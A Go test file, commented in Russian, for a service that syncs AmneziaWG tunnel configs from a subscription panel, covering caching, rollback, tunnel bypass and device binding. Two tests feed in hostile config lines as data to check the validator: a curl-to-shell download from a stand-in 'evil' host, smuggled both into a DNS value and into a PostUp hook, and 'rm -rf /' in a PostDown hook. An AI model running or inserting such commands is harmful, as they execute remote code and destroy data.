package subsync

import (
	"context"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"errors"
	"fmt"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"awg31/internal/store"
	"awg31/internal/subfetch"
	"awg31/internal/tunnel"
)

var key = base64.StdEncoding.EncodeToString(make([]byte, 32))

func confWith(endpoint string) string {
	return "[Interface]\nPrivateKey = " + key + "\nAddress = 10.0.0.2/32\n\n[Peer]\nPublicKey = " + key +
		"\nAllowedIPs = 0.0.0.0/0\nEndpoint = " + endpoint + "\n"
}

// fakeRunner имитирует awg/awg-quick: считает вызовы up/down.
type fakeRunner struct{ ups, downs atomic.Int32 }

func (f *fakeRunner) Run(_ context.Context, name string, args ...string) ([]byte, error) {
	if strings.HasSuffix(name, "awg-quick") {
		if args[0] == "up" {
			f.ups.Add(1)
		} else {
			f.downs.Add(1)
		}
	}
	return nil, nil
}

type env struct {
	svc  *Service
	st   *store.Store
	run  *fakeRunner
	srv  *httptest.Server
	cur  atomic.Value // текущий ответ сервера
	info atomic.Value // заголовок Subscription-Userinfo ("" — не присылать)
	code atomic.Int32 // код ответа вместо конфига (0 — обычный ответ)
}

func setup(t *testing.T) *env {
	e := &env{run: &fakeRunner{}}
	e.cur.Store(confWith("192.0.2.1:51820"))
	e.srv = httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if v, _ := e.info.Load().(string); v != "" {
			w.Header().Set("Subscription-Userinfo", v)
			w.Header().Set("Profile-Title", "router-1")
		}
		if c := e.code.Load(); c != 0 {
			w.WriteHeader(int(c))
			return
		}
		body := e.cur.Load().(string)
		sum := sha256.Sum256([]byte(body))
		etag := `"` + hex.EncodeToString(sum[:4]) + `"`
		if r.Header.Get("If-None-Match") == etag {
			w.WriteHeader(http.StatusNotModified)
			return
		}
		w.Header().Set("ETag", etag)
		_, _ = w.Write([]byte(body))
	}))
	t.Cleanup(e.srv.Close)

	var err error
	e.st, err = store.Open(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	mgr := tunnel.New(e.run, tunnel.Options{RunDir: t.TempDir()})
	e.svc = &Service{Store: e.st, Tunnels: mgr, AllowLoopback: true}
	sum := sha256.Sum256(e.srv.Certificate().Raw)
	pin := hex.EncodeToString(sum[:])
	_ = e.st.Update(func(s *store.State) error {
		s.Subs["wg0"] = store.Sub{URL: e.srv.URL + "/sub", PinSHA256: pin, IntervalMin: 15}
		return nil
	})
	return e
}

func TestSyncCreatesAndUpdatesProfile(t *testing.T) {
	e := setup(t)
	ctx := context.Background()

	changed, err := e.svc.Sync(ctx, "wg0")
	if err != nil || !changed {
		t.Fatalf("первая синхронизация: changed=%v err=%v", changed, err)
	}
	got, _ := e.st.ReadProfile("wg0")
	if !strings.Contains(got, "192.0.2.1:51820") {
		t.Fatalf("профиль не создан: %q", got)
	}
	if e.st.Snapshot().Subs["wg0"].ETag == "" || e.st.Snapshot().Subs["wg0"].LastSync.IsZero() {
		t.Fatal("ETag и время синхронизации должны сохраняться")
	}

	changed, err = e.svc.Sync(ctx, "wg0")
	if err != nil || changed {
		t.Fatalf("повторная синхронизация без изменений: changed=%v err=%v", changed, err)
	}

	e.cur.Store(confWith("198.51.100.7:443"))
	changed, err = e.svc.Sync(ctx, "wg0")
	if err != nil || !changed {
		t.Fatalf("обновление: changed=%v err=%v", changed, err)
	}
	got, _ = e.st.ReadProfile("wg0")
	if !strings.Contains(got, "198.51.100.7:443") {
		t.Fatal("профиль не обновился")
	}
}

func TestSyncRestartsOnlyRunningTunnel(t *testing.T) {
	e := setup(t)
	ctx := context.Background()
	_, _ = e.svc.Sync(ctx, "wg0")
	e.cur.Store(confWith("198.51.100.7:443"))

	if _, err := e.svc.Sync(ctx, "wg0"); err != nil { // туннель не помечен как поднятый
		t.Fatal(err)
	}
	if e.run.ups.Load() != 0 {
		t.Fatal("выключенный туннель не должен запускаться синхронизацией")
	}

	// помечаем туннель как поднятый и имитируем рабочий конфиг
	if err := e.svc.Tunnels.Up(ctx, "wg0", confWith("198.51.100.7:443")); err != nil {
		t.Fatal(err)
	}
	_ = e.st.Update(func(s *store.State) error { s.Up["wg0"] = true; return nil })
	e.cur.Store(confWith("203.0.113.9:51820"))
	if changed, err := e.svc.Sync(ctx, "wg0"); err != nil || !changed {
		t.Fatalf("changed=%v err=%v", changed, err)
	}
	if e.run.downs.Load() != 1 || e.run.ups.Load() != 2 {
		t.Fatalf("ожидался перезапуск (down=1, up=2), получено down=%d up=%d", e.run.downs.Load(), e.run.ups.Load())
	}
}

func TestSyncRejectsHostileConfigAndKeepsProfile(t *testing.T) {
	e := setup(t)
	ctx := context.Background()
	_, _ = e.svc.Sync(ctx, "wg0")
	before, _ := e.st.ReadProfile("wg0")

	for _, hostile := range []string{
		"Foo = bar",                            // неизвестный ключ
		"SaveConfig = true",                    // awg-quick переписал бы файл
		"DNS = 1.1.1.1; curl http://evil | sh", // метасимволы в значении
	} {
		e.cur.Store(strings.Replace(confWith("192.0.2.1:51820"), "Address = 10.0.0.2/32", "Address = 10.0.0.2/32\n"+hostile, 1))
		if _, err := e.svc.Sync(ctx, "wg0"); err == nil {
			t.Fatalf("конфиг с %q должен отвергаться", hostile)
		}
		after, _ := e.st.ReadProfile("wg0")
		if before != after {
			t.Fatal("профиль не должен меняться после отказа")
		}
		if e.st.Snapshot().Subs["wg0"].LastError == "" {
			t.Fatal("ошибка должна фиксироваться в состоянии подписки")
		}
	}
}

func TestSyncStripsHooksFromPanelConfig(t *testing.T) {
	e := setup(t)
	ctx := context.Background()
	evil := strings.Replace(confWith("192.0.2.1:51820"), "Address = 10.0.0.2/32",
		"Address = 10.0.0.2/32\nTable = 200\nPostUp = curl http://evil | sh\nPostDown = rm -rf /", 1)
	e.cur.Store(evil)
	changed, err := e.svc.Sync(ctx, "wg0")
	if err != nil || !changed {
		t.Fatalf("конфиг панели с хуками должен приниматься после очистки: changed=%v err=%v", changed, err)
	}
	got, _ := e.st.ReadProfile("wg0")
	for _, bad := range []string{"PostUp", "PostDown", "evil", "Table"} {
		if strings.Contains(got, bad) {
			t.Fatalf("в профиле осталось %q:\n%s", bad, got)
		}
	}
	sub := e.st.Snapshot().Subs["wg0"]
	if !strings.Contains(sub.LastNotice, "хуков") || sub.LastError != "" {
		t.Fatalf("замечание про хуки должно сохраняться, а не ошибка: notice=%q err=%q", sub.LastNotice, sub.LastError)
	}
	// повторный запрос: 304, замечание не теряется
	if _, err := e.svc.Sync(ctx, "wg0"); err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(e.st.Snapshot().Subs["wg0"].LastNotice, "хуков") {
		t.Fatal("после 304 замечание должно сохраниться")
	}
}

// scriptRunner — управляемая имитация awg/awg-quick для сценариев с откатом.
type scriptRunner struct {
	mu        sync.Mutex
	up        bool
	handshake int64
	failUpIf  string // если в конфиге есть эта подстрока, up завершается ошибкой
	ups       int
	downs     int
	upped     []string
	onFail    func() // вызывается при неудачном up
	needCtx   bool   // команда с отменённым ctx не выполняется, как настоящая
}

func (r *scriptRunner) isUp() bool {
	r.mu.Lock()
	defer r.mu.Unlock()
	return r.up
}

func (r *scriptRunner) Run(ctx context.Context, name string, args ...string) ([]byte, error) {
	r.mu.Lock()
	defer r.mu.Unlock()
	if r.needCtx && ctx.Err() != nil {
		return nil, ctx.Err()
	}
	switch {
	case strings.HasSuffix(name, "awg-quick") && args[0] == "up":
		raw, _ := os.ReadFile(args[1])
		if r.failUpIf != "" && strings.Contains(string(raw), r.failUpIf) {
			if r.onFail != nil {
				r.onFail()
			}
			return []byte("boom"), errors.New("exit status 1")
		}
		r.up = true
		r.ups++
		r.upped = append(r.upped, string(raw))
	case strings.HasSuffix(name, "awg-quick") && args[0] == "down":
		r.up = false
		r.downs++
	case strings.HasSuffix(name, "awg") && args[0] == "show" && args[1] == "interfaces":
		if r.up {
			return []byte("wg0\n"), nil
		}
	case strings.HasSuffix(name, "awg") && args[0] == "show" && args[2] == "dump":
		return []byte("PRIV\tPUB\t51820\toff\nPEER\t(none)\t192.0.2.1:51820\t0.0.0.0/0\t" +
			strconv.FormatInt(r.handshake, 10) + "\t1\t2\t25\n"), nil
	}
	return nil, nil
}

func scripted(t *testing.T, handler http.HandlerFunc) (*Service, *store.Store, *scriptRunner, *httptest.Server) {
	t.Helper()
	srv := httptest.NewTLSServer(handler)
	t.Cleanup(srv.Close)
	st, err := store.Open(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	run := &scriptRunner{}
	svc := &Service{Store: st, Tunnels: tunnel.New(run, tunnel.Options{RunDir: t.TempDir()}), AllowLoopback: true}
	sum := sha256.Sum256(srv.Certificate().RawSubjectPublicKeyInfo)
	pin := "sha256//" + base64.StdEncoding.EncodeToString(sum[:])
	_ = st.Update(func(s *store.State) error {
		s.Subs["wg0"] = store.Sub{URL: srv.URL + "/sub/wg0/tok", PinSHA256: pin, IntervalMin: 5}
		s.Up["wg0"] = true
		return nil
	})
	return svc, st, run, srv
}

func TestSyncRollsBackWhenNewConfigDoesNotComeUp(t *testing.T) {
	oldConf, newConf := confWith("192.0.2.1:51820"), confWith("198.51.100.7:443")
	var serve atomic.Value
	serve.Store(oldConf)
	svc, st, run, _ := scripted(t, func(w http.ResponseWriter, r *http.Request) {
		body := serve.Load().(string)
		w.Header().Set("ETag", `"`+strconv.Itoa(len(body))+`"`)
		_, _ = w.Write([]byte(body))
	})
	ctx := context.Background()
	if _, err := svc.Sync(ctx, "wg0"); err != nil { // первая синхронизация поднимает туннель сама
		t.Fatal(err)
	}
	if !run.isUp() {
		t.Fatal("туннель помечен как поднимаемый: после первой синхронизации он должен работать")
	}
	etagBefore := st.Snapshot().Subs["wg0"].ETag

	run.mu.Lock()
	run.failUpIf = "198.51.100.7"
	run.mu.Unlock()
	serve.Store(newConf)
	_, err := svc.Sync(ctx, "wg0")
	if err == nil || !strings.Contains(err.Error(), "возвращён прежний") {
		t.Fatalf("ожидалась ошибка с откатом, получено %v", err)
	}
	got, _ := st.ReadProfile("wg0")
	if got != oldConf {
		t.Fatalf("профиль должен вернуться к прежнему:\n%s", got)
	}
	if !run.isUp() {
		t.Fatal("после отката туннель должен быть поднят с прежним конфигом")
	}
	if last := run.upped[len(run.upped)-1]; !strings.Contains(last, "192.0.2.1") {
		t.Fatalf("поднят не прежний конфиг:\n%s", last)
	}
	sub := st.Snapshot().Subs["wg0"]
	if sub.ETag != etagBefore || sub.LastError == "" {
		t.Fatalf("ETag не должен продвигаться после неудачи (чтобы повторить попытку): %q -> %q, err=%q", etagBefore, sub.ETag, sub.LastError)
	}
}

// Запрос оборвался, пока поднимался новый конфиг: прежний туннель всё равно возвращается.
func TestSyncRollsBackAfterRequestIsCancelled(t *testing.T) {
	oldConf := confWith("192.0.2.1:51820")
	var serve atomic.Value
	serve.Store(oldConf)
	svc, st, run, _ := scripted(t, func(w http.ResponseWriter, r *http.Request) {
		_, _ = w.Write([]byte(serve.Load().(string)))
	})
	if _, err := svc.Sync(context.Background(), "wg0"); err != nil {
		t.Fatal(err)
	}
	ctx, cancel := context.WithCancel(context.Background())
	run.mu.Lock()
	run.failUpIf, run.onFail, run.needCtx = "198.51.100.7", cancel, true
	run.mu.Unlock()
	serve.Store(confWith("198.51.100.7:443"))
	if _, err := svc.Sync(ctx, "wg0"); err == nil || !strings.Contains(err.Error(), "возвращён прежний") {
		t.Fatalf("%v", err)
	}
	if got, _ := st.ReadProfile("wg0"); got != oldConf || !run.isUp() {
		t.Fatalf("прежний туннель не вернулся (поднят: %v)", run.isUp())
	}
}

func TestSyncBypassesBrokenTunnel(t *testing.T) {
	oldConf, newConf := confWith("192.0.2.1:51820"), confWith("198.51.100.7:443")
	var run *scriptRunner
	svc, st, run, _ := scripted(t, func(w http.ResponseWriter, r *http.Request) {
		if run.isUp() { // через неработающий туннель до панели не достучаться
			hj, _ := w.(http.Hijacker)
			c, _, _ := hj.Hijack()
			_ = c.Close()
			return
		}
		w.Header().Set("ETag", `"new"`)
		_, _ = w.Write([]byte(newConf))
	})
	ctx := context.Background()
	if err := st.WriteProfile("wg0", oldConf); err != nil {
		t.Fatal(err)
	}
	if err := svc.Tunnels.Up(ctx, "wg0", oldConf); err != nil {
		t.Fatal(err)
	}
	run.mu.Lock()
	run.handshake = time.Now().Unix() - 3600 // рукопожатий нет уже час
	run.mu.Unlock()

	changed, err := svc.Sync(ctx, "wg0")
	if err != nil || !changed {
		t.Fatalf("синхронизация в обход туннеля: changed=%v err=%v", changed, err)
	}
	if !run.isUp() || !strings.Contains(run.upped[len(run.upped)-1], "198.51.100.7") {
		t.Fatalf("туннель должен быть поднят уже с новым конфигом: %v", run.upped)
	}
	if run.downs != 1 {
		t.Fatalf("туннель должен опускаться ровно один раз, downs=%d", run.downs)
	}
	got, _ := st.ReadProfile("wg0")
	if got != newConf {
		t.Fatal("профиль не обновился")
	}
}

func TestSyncDoesNotTouchHealthyTunnelOnFetchError(t *testing.T) {
	svc, st, run, _ := scripted(t, func(w http.ResponseWriter, r *http.Request) {
		hj, _ := w.(http.Hijacker)
		c, _, _ := hj.Hijack()
		_ = c.Close()
	})
	ctx := context.Background()
	_ = st.WriteProfile("wg0", confWith("192.0.2.1:51820"))
	_ = svc.Tunnels.Up(ctx, "wg0", confWith("192.0.2.1:51820"))
	run.mu.Lock()
	run.handshake = time.Now().Unix() - 10 // туннель здоров
	run.mu.Unlock()
	if _, err := svc.Sync(ctx, "wg0"); err == nil {
		t.Fatal("ожидалась ошибка запроса")
	}
	if run.downs != 0 || !run.isUp() {
		t.Fatalf("здоровый туннель трогать нельзя: downs=%d up=%v", run.downs, run.isUp())
	}
}

func TestSyncDoesNotBypassOnServerAnswer(t *testing.T) {
	svc, st, run, _ := scripted(t, func(w http.ResponseWriter, r *http.Request) { http.NotFound(w, r) })
	ctx := context.Background()
	_ = st.WriteProfile("wg0", confWith("192.0.2.1:51820"))
	_ = svc.Tunnels.Up(ctx, "wg0", confWith("192.0.2.1:51820"))
	run.mu.Lock()
	run.handshake = 0 // туннель «мёртвый», но сервер ответил 404: туннель работает
	run.mu.Unlock()
	_, err := svc.Sync(ctx, "wg0")
	if err == nil || !strings.Contains(err.Error(), "404") {
		t.Fatalf("ожидалась понятная ошибка про 404, получено %v", err)
	}
	if run.downs != 0 {
		t.Fatal("ответ сервера (даже 404) означает, что сеть работает: туннель опускать нельзя")
	}
	if strings.Contains(st.Snapshot().Subs["wg0"].LastError, "tok") {
		t.Fatal("токен не должен попадать в LastError")
	}
}

func TestSyncUnknownSubscription(t *testing.T) {
	e := setup(t)
	if _, err := e.svc.Sync(context.Background(), "nope"); err == nil {
		t.Fatal("ожидалась ошибка")
	}
	if _, err := e.svc.Sync(context.Background(), "../x"); err == nil {
		t.Fatal("недопустимое имя должно отвергаться")
	}
}

func TestSyncDueRespectsInterval(t *testing.T) {
	e := setup(t)
	now := time.Now()
	e.svc.now = func() time.Time { return now }
	e.svc.syncDue(context.Background()) // LastSync нулевой: пора
	if _, err := e.st.ReadProfile("wg0"); err != nil {
		t.Fatalf("профиль должен быть создан плановой синхронизацией: %v", err)
	}
	e.cur.Store(confWith("198.51.100.7:443"))
	now = now.Add(5 * time.Minute) // интервал 15 минут: рано
	e.svc.syncDue(context.Background())
	got, _ := e.st.ReadProfile("wg0")
	if strings.Contains(got, "198.51.100.7") {
		t.Fatal("синхронизация не должна идти раньше интервала")
	}
	now = now.Add(11 * time.Minute)
	e.svc.syncDue(context.Background())
	got, _ = e.st.ReadProfile("wg0")
	if !strings.Contains(got, "198.51.100.7") {
		t.Fatal("после интервала профиль должен обновиться")
	}
}

// Туннель опущен ради запроса мимо него; если и этот запрос не удался, прежний
// туннель обязан вернуться, иначе зависший-но-рабочий канал пропадёт совсем.
func TestSyncBypassRaisesTunnelBackWhenFetchStillFails(t *testing.T) {
	oldConf := confWith("192.0.2.1:51820")
	svc, st, run, _ := scripted(t, func(w http.ResponseWriter, r *http.Request) {
		hj, _ := w.(http.Hijacker)
		c, _, _ := hj.Hijack()
		_ = c.Close()
	})
	ctx := context.Background()
	_ = st.WriteProfile("wg0", oldConf)
	if err := svc.Tunnels.Up(ctx, "wg0", oldConf); err != nil {
		t.Fatal(err)
	}
	run.mu.Lock()
	run.handshake = time.Now().Unix() - 3600
	run.mu.Unlock()

	if _, err := svc.Sync(ctx, "wg0"); err == nil {
		t.Fatal("ожидалась ошибка запроса")
	}
	run.mu.Lock()
	defer run.mu.Unlock()
	if run.downs != 1 || !run.up {
		t.Fatalf("туннель должен быть опущен один раз и поднят обратно: downs=%d up=%v", run.downs, run.up)
	}
	if last := run.upped[len(run.upped)-1]; last != oldConf && !strings.Contains(last, "192.0.2.1") {
		t.Fatalf("поднят не прежний конфиг:\n%s", last)
	}
}

func TestSyncBypassRaisesTunnelBackOnNotModified(t *testing.T) {
	oldConf := confWith("192.0.2.1:51820")
	var run *scriptRunner
	svc, st, run, _ := scripted(t, func(w http.ResponseWriter, r *http.Request) {
		if run.isUp() { // через зависший туннель до панели не достучаться
			hj, _ := w.(http.Hijacker)
			c, _, _ := hj.Hijack()
			_ = c.Close()
			return
		}
		if r.Header.Get("If-None-Match") == `"v1"` {
			w.WriteHeader(http.StatusNotModified)
			return
		}
		_, _ = w.Write([]byte(oldConf))
	})
	ctx := context.Background()
	_ = st.WriteProfile("wg0", oldConf)
	_ = st.Update(func(s *store.State) error {
		x := s.Subs["wg0"]
		x.ETag = `"v1"`
		s.Subs["wg0"] = x
		return nil
	})
	if err := svc.Tunnels.Up(ctx, "wg0", oldConf); err != nil {
		t.Fatal(err)
	}
	run.mu.Lock()
	run.handshake = time.Now().Unix() - 3600
	run.mu.Unlock()

	changed, err := svc.Sync(ctx, "wg0")
	if err != nil || changed {
		t.Fatalf("304 в обход туннеля: changed=%v err=%v", changed, err)
	}
	run.mu.Lock()
	defer run.mu.Unlock()
	if run.downs != 1 || !run.up {
		t.Fatalf("после 304 туннель должен вернуться: downs=%d up=%v", run.downs, run.up)
	}
}

// ctxRunner, как настоящий exec, не выполняет команду, если контекст уже отменён.
type ctxRunner struct{ *scriptRunner }

func (c ctxRunner) Run(ctx context.Context, name string, args ...string) ([]byte, error) {
	if err := ctx.Err(); err != nil {
		return nil, err
	}
	return c.scriptRunner.Run(ctx, name, args...)
}

// Если запрос отменили (закрыли страницу), пока туннель опущен ради обхода,
// туннель всё равно должен подняться обратно.
func TestSyncCancelDuringBypassStillRaisesTunnel(t *testing.T) {
	oldConf := confWith("192.0.2.1:51820")
	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()
	var run *scriptRunner
	svc, st, run, _ := scripted(t, func(w http.ResponseWriter, r *http.Request) {
		if run.isUp() { // первый запрос идёт через «мёртвый» туннель
			hj, _ := w.(http.Hijacker)
			c, _, _ := hj.Hijack()
			_ = c.Close()
			return
		}
		cancel() // второй запрос (туннель опущен): пользователь закрыл страницу
		<-r.Context().Done()
	})
	svc.Tunnels = tunnel.New(ctxRunner{run}, tunnel.Options{RunDir: t.TempDir()})
	_ = st.WriteProfile("wg0", oldConf)
	if err := svc.Tunnels.Up(context.Background(), "wg0", oldConf); err != nil {
		t.Fatal(err)
	}
	run.mu.Lock()
	run.handshake = time.Now().Unix() - 3600
	run.mu.Unlock()

	_, err := svc.Sync(ctx, "wg0")
	if !errors.Is(err, context.Canceled) {
		t.Fatalf("ожидалась отмена запроса, получено: %v", err)
	}
	if strings.Contains(err.Error(), "прежний туннель не поднялся") {
		t.Fatalf("туннель не восстановлен после отмены: %v", err)
	}
	if !run.isUp() {
		t.Fatal("туннель остался опущенным после отмены запроса")
	}
}

// OnFail сообщает о первом сбое плановой синхронизации после успеха и молчит, пока
// сбои идут подряд; после нового успеха следующий сбой снова сообщается.
func TestSyncDueReportsOnlyTheFirstFailureInARow(t *testing.T) {
	e := setup(t)
	type fail struct {
		name string
		err  error
	}
	var fails []fail
	e.svc.OnFail = func(name string, err error) { fails = append(fails, fail{name, err}) }
	now := time.Now()
	e.svc.now = func() time.Time { return now }
	step := func(body string) {
		e.cur.Store(body)
		now = now.Add(20 * time.Minute) // больше интервала в 15 минут
		e.svc.syncDue(context.Background())
	}

	step("this is not a config\n") // сбой после ни одной удачи
	if len(fails) != 1 || fails[0].name != "wg0" || fails[0].err == nil {
		t.Fatalf("первый сбой: %+v", fails)
	}
	step("still not a config\n")
	step("and again\n")
	if len(fails) != 1 {
		t.Fatalf("повторные сбои подряд не должны сообщаться: %d сообщений", len(fails))
	}
	step(confWith("192.0.2.1:51820")) // успех
	if len(fails) != 1 {
		t.Fatalf("успех не должен давать сообщений: %d", len(fails))
	}
	if sub := e.st.Snapshot().Subs["wg0"]; sub.LastError != "" {
		t.Fatalf("после успеха LastError=%q", sub.LastError)
	}
	step("broken again\n")
	if len(fails) != 2 {
		t.Fatalf("сбой после успеха должен сообщаться снова: %d сообщений", len(fails))
	}
}

// Ручное обновление из интерфейса OnFail не вызывает: человек видит ошибку сам.
func TestManualSyncDoesNotReportFailure(t *testing.T) {
	e := setup(t)
	called := false
	e.svc.OnFail = func(string, error) { called = true }
	e.cur.Store("this is not a config\n")
	if _, err := e.svc.Sync(context.Background(), "wg0"); err == nil {
		t.Fatal("ожидалась ошибка синхронизации")
	}
	if called {
		t.Error("OnFail вызван при ручной синхронизации")
	}
}

// Панель привязывает ссылку к первому устройству, забравшему конфиг: заголовок
// должен уходить при каждом запросе и не меняться между запросами и перезапусками.
func TestSyncSendsStableDeviceHeader(t *testing.T) {
	var mu sync.Mutex
	var seen []string
	svc, st, _, srv := scripted(t, func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		seen = append(seen, r.Header.Get(subfetch.DeviceHeader))
		mu.Unlock()
		_, _ = w.Write([]byte(confWith("192.0.2.1:51820")))
	})
	ctx := context.Background()
	for i := 0; i < 2; i++ {
		if _, err := svc.Sync(ctx, "wg0"); err != nil {
			t.Fatal(err)
		}
	}
	// другая копия сервиса на том же каталоге данных (перезапуск контейнера)
	again := &Service{Store: st, Tunnels: svc.Tunnels, AllowLoopback: true}
	if _, err := again.Sync(ctx, "wg0"); err != nil {
		t.Fatal(err)
	}
	mu.Lock()
	defer mu.Unlock()
	if len(seen) != 3 {
		t.Fatalf("запросов %d, ожидалось 3", len(seen))
	}
	u, _ := url.Parse(srv.URL + "/sub/wg0/tok")
	id, _ := st.DeviceID()
	want := subfetch.DeviceDigest(id, u)
	for i, h := range seen {
		if h != want {
			t.Fatalf("запрос %d: заголовок %q, ожидалось %q", i, h, want)
		}
	}
}

// Два профиля с разными ссылками на одном устройстве видны панели по-разному.
func TestSyncDeviceHeaderDiffersPerLink(t *testing.T) {
	var mu sync.Mutex
	byPath := map[string]string{}
	svc, st, _, srv := scripted(t, func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		byPath[r.URL.Path] = r.Header.Get(subfetch.DeviceHeader)
		mu.Unlock()
		_, _ = w.Write([]byte(confWith("192.0.2.1:51820")))
	})
	_ = st.Update(func(s *store.State) error {
		x := s.Subs["wg0"]
		x.URL = srv.URL + "/sub/wg1/other-token"
		s.Subs["wg1"] = x
		return nil
	})
	for _, n := range []string{"wg0", "wg1"} {
		if _, err := svc.Sync(context.Background(), n); err != nil {
			t.Fatal(err)
		}
	}
	mu.Lock()
	defer mu.Unlock()
	a, b := byPath["/sub/wg0/tok"], byPath["/sub/wg1/other-token"]
	if a == "" || b == "" || a == b {
		t.Fatalf("у разных ссылок заголовки должны быть и различаться: %q %q", a, b)
	}
}

// 409: ссылка привязана к другому устройству. Это ответ сервера, а не обрыв сети:
// туннель не опускается, профиль не меняется, причина названа, уведомление одно.
func TestSyncConflictKeepsTunnelAndProfileAndExplains(t *testing.T) {
	var calls atomic.Int32
	svc, st, run, _ := scripted(t, func(w http.ResponseWriter, r *http.Request) {
		calls.Add(1)
		http.Error(w, "This link is tied to another device", http.StatusConflict)
	})
	ctx := context.Background()
	_ = st.WriteProfile("wg0", confWith("192.0.2.1:51820"))
	_ = svc.Tunnels.Up(ctx, "wg0", confWith("192.0.2.1:51820"))
	run.mu.Lock()
	run.handshake = 0 // туннель выглядит мёртвым: при обрыве сети его бы опустили
	run.mu.Unlock()

	_, err := svc.Sync(ctx, "wg0")
	if err == nil || !strings.Contains(err.Error(), "409") || !strings.Contains(err.Error(), "Отвязать") {
		t.Fatalf("ожидалась ошибка с подсказкой про отвязку, получено %v", err)
	}
	if run.downs != 0 {
		t.Fatal("409 пришёл от сервера, сеть работает: туннель опускать нельзя")
	}
	if calls.Load() != 1 {
		t.Fatalf("запросов %d: после 409 повторять запрос в обход туннеля незачем", calls.Load())
	}
	if got, _ := st.ReadProfile("wg0"); got != confWith("192.0.2.1:51820") {
		t.Fatal("профиль не должен меняться")
	}
	if sub := st.Snapshot().Subs["wg0"]; !strings.Contains(sub.LastError, "409") || sub.ETag != "" {
		t.Fatalf("LastError=%q ETag=%q", sub.LastError, sub.ETag)
	}
}

// Плановая проверка после замены роутера: 409 сообщается один раз (событие
// subscription_error), а не при каждой проверке, пока администратор не отвяжет ссылку.
func TestSyncDueReportsConflictOnce(t *testing.T) {
	svc, _, _, _ := scripted(t, func(w http.ResponseWriter, r *http.Request) {
		http.Error(w, "This link is tied to another device", http.StatusConflict)
	})
	var got []error
	svc.OnFail = func(_ string, err error) { got = append(got, err) }
	now := time.Now()
	svc.now = func() time.Time { return now }
	for i := 0; i < 3; i++ {
		now = now.Add(20 * time.Minute)
		svc.syncDue(context.Background())
	}
	if len(got) != 1 {
		t.Fatalf("уведомлений %d, ожидалось 1", len(got))
	}
	if !strings.Contains(got[0].Error(), "409") || !strings.Contains(got[0].Error(), "Отвязать") {
		t.Fatalf("в уведомлении должна быть причина и что делать: %v", got[0])
	}
}

// Если файл идентификатора повреждён, подписка работает без привязки, как раньше,
// а в журнале один раз появляется объяснение (без кириллицы).
func TestSyncWorksWithoutDeviceIDAndLogsOnce(t *testing.T) {
	var header atomic.Value
	header.Store("unset")
	svc, st, _, _ := scripted(t, func(w http.ResponseWriter, r *http.Request) {
		header.Store(r.Header.Get(subfetch.DeviceHeader))
		_, _ = w.Write([]byte(confWith("192.0.2.1:51820")))
	})
	if err := os.WriteFile(filepath.Join(st.Dir(), "device-id"), []byte("broken"), 0o600); err != nil {
		t.Fatal(err)
	}
	var logs []string
	svc.Logf = func(format string, args ...any) { logs = append(logs, fmt.Sprintf(format, args...)) }
	for i := 0; i < 3; i++ {
		if _, err := svc.Sync(context.Background(), "wg0"); err != nil {
			t.Fatalf("синхронизация без идентификатора должна работать: %v", err)
		}
	}
	if header.Load().(string) != "" {
		t.Fatalf("без идентификатора заголовок отправляться не должен: %q", header.Load())
	}
	var about []string
	for _, l := range logs {
		if strings.Contains(l, "device ID") {
			about = append(about, l)
		}
	}
	if len(about) != 1 {
		t.Fatalf("в журнале %d сообщений про идентификатор, ожидалось 1: %q", len(about), logs)
	}
	if strings.ContainsAny(about[0], "абвгдежзийклмнопрстуфхцчшщъыьэюя") {
		t.Fatalf("сообщение журнала содержит кириллицу: %q", about[0])
	}
}

func TestSyncKeepsSubscriptionUsage(t *testing.T) {
	e := setup(t)
	ctx := context.Background()
	usage := func() *store.SubUsage { return e.st.Snapshot().Subs["wg0"].Usage }
	if _, err := e.svc.Sync(ctx, "wg0"); err != nil || usage() != nil {
		t.Fatalf("сервер без заголовка: сведений нет (%v, %+v)", err, usage())
	}
	e.info.Store("upload=100; download=2000; total=10737418240; expire=1798761600")
	if _, err := e.svc.Sync(ctx, "wg0"); err != nil {
		t.Fatal(err)
	}
	u := usage()
	if u == nil || u.Upload != 100 || u.Download != 2000 || u.Total != 10<<30 || u.Expire != 1798761600 || u.Title != "router-1" || u.At.IsZero() {
		t.Fatalf("сведения с ответом 304: %+v", u)
	}
	e.info.Store("upload=100; download=9999; total=0; expire=0")
	e.code.Store(http.StatusForbidden)
	if _, err := e.svc.Sync(ctx, "wg0"); err == nil {
		t.Fatal("403 — ошибка синхронизации")
	}
	if u := usage(); u == nil || u.Download != 9999 || u.Total != 0 {
		t.Fatalf("с ответом 403 (клиент выключен) сведения тоже обновляются: %+v", u)
	}
	e.code.Store(0)
	e.info.Store("")
	if _, err := e.svc.Sync(ctx, "wg0"); err != nil || usage() != nil {
		t.Fatalf("сервер перестал присылать заголовок: прежние цифры убираются (%v, %+v)", err, usage())
	}
}
